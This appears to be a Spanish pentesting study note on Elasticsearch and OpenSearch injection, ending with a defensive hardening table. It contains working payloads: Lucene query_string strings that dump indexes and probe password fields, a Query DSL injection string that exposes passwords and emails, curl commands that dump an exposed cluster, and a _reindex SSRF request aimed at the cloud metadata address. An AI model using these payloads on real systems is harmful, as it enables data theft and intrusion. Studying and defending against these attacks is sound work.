---
tags:
  - Web/Red-Team
  - NoSQLi
  - Pentesting/Explotacion
Descripción: "Inyección en el Query DSL y en la sintaxis Lucene de query_string, abuso de scripting Painless y por qué la seguridad por defecto de la versión 8 cambió el panorama"
Fecha de actualización: 2026-12-17
Nota previa: "[[09 - Redis - inyección de comandos y abuso del protocolo]]"
Nota siguiente: "[[11 - CouchDB]]"
Area: "[[NoSQL Injection.base|NoSQL Injection]]"
---

<mark style="background: #ADCCFFA6;">Elasticsearch es un motor de búsqueda distribuido sobre Lucene con una API REST en JSON</mark>, y en una arquitectura web típica es el backend del buscador. OpenSearch es el fork que AWS mantiene desde el cambio de licencia de 2021; comparte API y vulnerabilidades, así que todo lo de esta nota aplica a ambos salvo donde se indique.

Es, con diferencia, el motor NoSQL que más veces aparece **expuesto** en un reconocimiento: su API es HTTP, su puerto por defecto (9200) parece un servicio web cualquiera, y durante años no traía autenticación.

# Las dos superficies: Query DSL y sintaxis Lucene

Elasticsearch acepta consultas de dos formas, y la diferencia determina qué se puede inyectar.

**Query DSL** — JSON estructurado. La inyección aquí es de **estructura**, igual que la inyección de operadores de MongoDB:

```json
{ "query": { "match": { "title": "<entrada del usuario>" } } }
```

**`query_string`** — una cadena con la sintaxis de Lucene, que el motor parsea. La inyección aquí es de **sintaxis**:

```json
{ "query": { "query_string": { "query": "title:<entrada del usuario>" } } }
```

<mark style="background: #FF5582A6;">`query_string` es el patrón vulnerable</mark>, y es extremadamente común porque es la forma cómoda de implementar un buscador con operadores (`AND`, `OR`, comillas) sin escribir un parser. La propia documentación de Elastic desaconseja exponerlo a usuarios finales y recomienda `simple_query_string`, que ignora la sintaxis mal formada en lugar de lanzar un error, y no admite los operadores peligrosos.

# Inyección en `query_string`: la sintaxis Lucene como payload

Los operadores de Lucene convierten un buscador en un volcador:

```text
# Volcar todo el índice
*
*:*

# Salir del campo al que la app te confina (title:<tu input>)
foo OR *:*
foo") OR (*:*
foo OR _id:*

# Buscar en OTRO campo del mismo índice
foo OR password:*
foo OR email:*@gmail.com
foo OR role:admin

# Comprobar si un campo existe (oráculo de esquema)
_exists_:password
_exists_:creditCard

# Rangos — extracción carácter a carácter sin regex
foo OR password:[a TO c]
foo OR createdAt:[2020 TO 2026]

# Comodines y regex (Lucene soporta ambos)
foo OR password:a*
foo OR password:/[a-c].*/
```

<mark style="background: #FFB86CA6;">El payload clave es `_exists_:<campo>`</mark>: te dice si un campo existe en el índice sin necesidad de poder leerlo. Combinado con una wordlist de nombres (`password`, `token`, `ssn`, `apiKey`, `internalNotes`) enumera el esquema completo — que en Elasticsearch es información valiosa, porque los índices suelen contener volcados completos de otras bases de datos.

Los **rangos** (`[a TO c]`) son el equivalente de la [[05 - Extracción de datos ciega y automatización#La optimización que importa: búsqueda binaria con clases de carácter|búsqueda binaria]] de MongoDB: permiten extraer un valor preguntando por mitades del alfabeto, con un oráculo de "¿hay resultados?".

> [!warning]+ `query_string` tiene su propio DoS
> La sintaxis Lucene admite comodines iniciales (`*foo`) y expresiones regulares. <mark style="background: #FF5582A6;">Un `*` al principio de un término obliga a recorrer el índice de términos completo</mark>, y una regex catastrófica hace lo mismo que un [[00 - Introducción a ReDoS|ReDoS]]. Por eso `allow_leading_wildcard` existe como opción y `search.allow_expensive_queries` permite desactivar la familia entera. Útil como oráculo *time-based*, peligroso como payload a ciegas en producción.

# Inyección en el Query DSL

Si la aplicación construye el JSON concatenando (en vez de serializar un objeto), se inyecta estructura:

```javascript
// Patrón vulnerable: construcción por concatenación de strings
const body = `{"query":{"match":{"title":"${q}"}}}`;
```

```text
q = x"}},"size":10000,"_source":["password","email"],"xx":{"match":{"a":"a
```

Lo que se busca con esto:

| Clave inyectada | Efecto |
| - | - |
| `"size": 10000` | Saltarse la paginación (el máximo por defecto es 10.000 *hits*) |
| `"_source": ["password"]` | Proyectar campos que la aplicación no muestra |
| `"aggs": {...}` | Agregaciones: sacar `terms` de un campo sensible sin leer documentos |
| `"sort": [{"password":"asc"}]` | Oráculo de orden sobre un campo invisible |
| `"script_fields": {...}` | Ejecutar Painless (ver abajo) |

<mark style="background: #8000E1A6;">Las agregaciones son el canal más limpio para exfiltrar sin leer documentos</mark>: un `terms` sobre `email.keyword` con `"size": 10000` devuelve la lista completa de valores distintos de ese campo, aunque la aplicación nunca muestre el campo en sus resultados.

# Acceso directo a la API

Si llegas al puerto 9200 (expuesto o por [[02 - Identificación de SSRF|SSRF]]), la API lo cuenta todo:

```shell-session
$ curl -s 'http://target:9200/'                       # versión y nombre del cluster
$ curl -s 'http://target:9200/_cat/indices?v'         # todos los índices y su tamaño
$ curl -s 'http://target:9200/_cat/nodes?v'           # nodos del cluster
$ curl -s 'http://target:9200/_mapping?pretty'        # el esquema completo de cada índice
$ curl -s 'http://target:9200/_all/_search?size=100&pretty'   # volcado de todo
$ curl -s 'http://target:9200/_cluster/settings?include_defaults=true&pretty' | grep -i script
```

<mark style="background: #FF5582A6;">`_cat/indices` es el primer comando</mark>: los nombres de los índices suelen ser autoexplicativos (`users-2026`, `pii-backup`, `logstash-prod`) y te dicen inmediatamente si el hallazgo es *informational* o una brecha de datos. `_mapping` da el esquema sin leer un solo documento, lo que importa cuando el volumen de datos hace inviable (y poco elegante) descargarlo todo.

> [!important]+ Lo que cambió en Elasticsearch 8: seguridad por defecto
> Hasta la versión 7, la autenticación y el TLS eran funciones de pago (X-Pack) y la inmensa mayoría de los despliegues iban **sin ninguna autenticación**. <mark style="background: #8000E1A6;">Desde **Elasticsearch 8.0**, la seguridad viene activada por defecto</mark>: TLS en el transporte, contraseña autogenerada para el usuario `elastic` y tokens de inscripción para los nodos. Un Elasticsearch abierto sin credenciales en 2026 significa versión 7 o anterior, o una desactivación deliberada (`xpack.security.enabled: false`) — ambas cosas son hallazgos por sí mismas. OpenSearch trae el *Security plugin* activado de forma equivalente. Comprobar la versión en `GET /` es, por tanto, el dato que más orienta el resto del test.

# Scripting: Painless y la herencia de Groovy

Elasticsearch permite ejecutar scripts dentro de una consulta, y ahí es donde el motor se acerca a la RCE.

```json
{ "query": { "bool": { "filter": { "script": { "script": {
    "source": "doc['price'].value > 100", "lang": "painless" } } } } } }
```

**Painless** es el lenguaje por defecto desde la versión 5. Está diseñado específicamente como *sandbox*: tipado, sin acceso al sistema de ficheros, sin red, con una allow-list de clases de la API de Java. <mark style="background: #FFB8EBA6;">No es un camino a RCE en una instalación moderna y parcheada</mark>, pero sí permite:

- Leer campos que la consulta no proyecta (`doc['password.keyword'].value`) y construir un oráculo booleano con ellos.
- `script_fields` para calcular y devolver valores derivados de campos ocultos.
- `script_score` para convertir el *score* de los resultados en un canal de exfiltración (el orden revela el valor).
- Consumir CPU en bucles → oráculo *time-based* y DoS.

Los lenguajes anteriores **sí** daban RCE directa, y por eso siguen apareciendo en objetivos legacy e imágenes de contenedor sin actualizar:

| CVE | Versión | Vector |
| - | - | - |
| CVE-2014-3120 | ES < 1.2 | `MVEL` con *dynamic scripting* habilitado → RCE |
| CVE-2015-1427 | ES 1.3.0–1.3.7, 1.4.0–1.4.2 | Escape del sandbox de **Groovy** → RCE |
| CVE-2015-5531 | ES < 1.6.1 | Path traversal en la API de snapshots → lectura arbitraria de ficheros |

<mark style="background: #FFB86CA6;">Encontrar una de estas versiones en 2026 es raro pero no imposible</mark>: Elasticsearch aparece empaquetado dentro de appliances, SIEM antiguos y stacks ELK montados una vez y nunca tocados. La versión se obtiene gratis en `GET /`.

# `_reindex` remoto: el SSRF de regalo

La API `_reindex` puede copiar desde un cluster remoto, y la URL de origen la decide quien lanza la petición:

```json
POST /_reindex
{ "source": { "remote": { "host": "http://169.254.169.254:80" }, "index": "x" },
  "dest":   { "index": "exfil" } }
```

<mark style="background: #FF5582A6;">Es un SSRF con el motor como proxy</mark>, útil para alcanzar metadatos de nube y servicios internos. El freno: Elasticsearch exige que el host esté en `reindex.remote.whitelist`, que por defecto está **vacía** — así que no funciona salvo que el administrador la haya rellenado (cosa que hace cualquiera que use `_reindex` legítimamente, normalmente con un comodín demasiado amplio). Comprobar `GET /_cluster/settings?include_defaults=true` y mirar esa clave es un chequeo de diez segundos.

# Defensa

| Medida | Qué cierra |
| - | - |
| **Nunca construir el JSON por concatenación** — usar el cliente oficial y pasar objetos | Inyección en el Query DSL |
| Sustituir `query_string` por `simple_query_string`, o por `match`/`multi_match` con `fields` fijo | Inyección de sintaxis Lucene |
| Fijar `_source` en el servidor con una allow-list de campos | Proyección de campos sensibles |
| Autenticación + TLS (por defecto en 8.x) y **RBAC con `field_level_security`/`document_level_security`** | Acceso directo y lectura de campos ajenos |
| `script.allowed_types: none` si la aplicación no usa scripting | Painless como oráculo y DoS |
| `search.allow_expensive_queries: false`, `allow_leading_wildcard: false` | DoS y oráculos *time-based* |
| `reindex.remote.whitelist` vacía o restringida a hosts concretos | El SSRF de `_reindex` |

<mark style="background: #8000E1A6;">La medida que más impacto tiene es la *field-level security*</mark>: aunque la inyección exista, un rol que no puede leer el campo `password` devuelve resultados sin él, pase lo que pase con la consulta. Es el equivalente al [[06 - Inyección en el aggregation pipeline#Prevención|usuario de solo lectura]] de MongoDB.

El siguiente motor documental lleva la API REST al extremo: en CouchDB, la base de datos **es** el servidor web. [[11 - CouchDB]].

> [!info]+ Fuentes
> - [Elastic — `query_string` query](https://www.elastic.co/guide/en/elasticsearch/reference/current/query-dsl-query-string-query.html) (la advertencia sobre exponerlo a usuarios) · [`simple_query_string`](https://www.elastic.co/guide/en/elasticsearch/reference/current/query-dsl-simple-query-string-query.html)
> - [Elastic — Security features enabled by default (8.0)](https://www.elastic.co/guide/en/elasticsearch/reference/current/configuring-stack-security.html) · [Painless scripting](https://www.elastic.co/guide/en/elasticsearch/painless/current/index.html) · [Field and document level security](https://www.elastic.co/guide/en/elasticsearch/reference/current/field-level-security.html)
> - [Elastic — Reindex from remote](https://www.elastic.co/guide/en/elasticsearch/reference/current/docs-reindex.html#reindex-from-remote)
> - [HackTricks — 9200 Pentesting Elasticsearch](https://book.hacktricks.wiki/en/network-services-pentesting/9200-pentesting-elasticsearch.html)
